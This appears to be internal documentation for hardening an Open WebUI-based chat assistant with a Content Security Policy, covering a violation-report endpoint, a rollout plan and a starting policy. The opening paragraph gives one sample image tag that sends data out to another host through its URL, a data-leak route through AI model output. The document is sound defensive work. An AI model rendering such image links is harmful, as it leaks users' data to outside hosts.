# Content Security Policy

A CSP header tells the browser which hosts a page may load scripts, images and connections from. For Bebbi Bot it is
the safety net behind the report sanitizer of Deep Research and the citation hooks: if model output ever renders an
`<img src="https://other-host/?d=...">`, the browser refuses to load it, so nothing leaves through the URL.

Open WebUI sets the headers from `CONTENT_SECURITY_POLICY` and `CONTENT_SECURITY_POLICY_REPORT_ONLY`
(`utils/security_headers.py`). It has no route for the browser's violation reports; `csp_report.py` adds one.

## Report endpoint (`csp_report.py`)

`DCC_ENABLE_CSP_REPORTS=True` adds `POST /api/v1/dcc/csp-report`. It accepts `application/csp-report` (`report-uri`)
and `application/reports+json` (`report-to`). Browsers send no credentials, so the route is open and keeps little:
the directive, the blocked origin (scheme and host, never path or query) and the page path. A new
(directive, origin) pair is logged once (`[CSPReport] CSP would block img-src from https://...`), then counts are
summed into one line per minute. Body at most 16 KB, at most 500 pairs tracked per pod.

## Rollout

1. Report-only on test, with the policy below and `report-uri /api/v1/dcc/csp-report` at its end.
2. Use the app for a week (chats with web search and citations, knowledge, code interpreter, Deep Research, the
   governance page, Word and PowerPoint downloads) and read the `[CSPReport]` lines. Add a source only where a
   feature needs it.
3. Same on uat, then switch the variable to `CONTENT_SECURITY_POLICY` (enforced), test first.

Starting policy (one line in the values):

```
default-src 'self'; script-src 'self' 'unsafe-inline' 'unsafe-eval' blob:; style-src 'self' 'unsafe-inline';
img-src 'self' data: blob:; font-src 'self' data:; connect-src 'self' wss: blob: data:; media-src 'self' blob: data:;
worker-src 'self' blob:; frame-src 'self' blob: data:; object-src 'none'; base-uri 'self'; form-action 'self';
report-uri /api/v1/dcc/csp-report
```

`img-src` is the line that matters for exfiltration; the script and style sources stay loose because the Svelte
build and Pyodide need inline and eval. Images that users paste from other sites stop rendering once it is enforced.
